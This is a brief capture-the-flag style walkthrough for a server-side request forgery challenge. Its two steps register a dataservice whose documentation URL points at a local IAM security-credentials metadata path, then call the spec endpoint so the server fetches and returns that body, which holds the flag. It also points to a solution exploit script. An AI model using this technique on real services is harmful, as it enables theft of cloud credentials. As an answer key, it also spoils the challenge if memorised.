# Walkthrough

1. Call `register_dataservice` with `machine_documentation_url` set to `http://127.0.0.1:8103/latest/meta-data/iam/security-credentials/lab-role`. Note the returned id.
2. Call `get_dataservice_openapi_spec` with that id. The server fetches your URL and returns the body, which holds the flag.

Run it: `python solution/exploit.py`
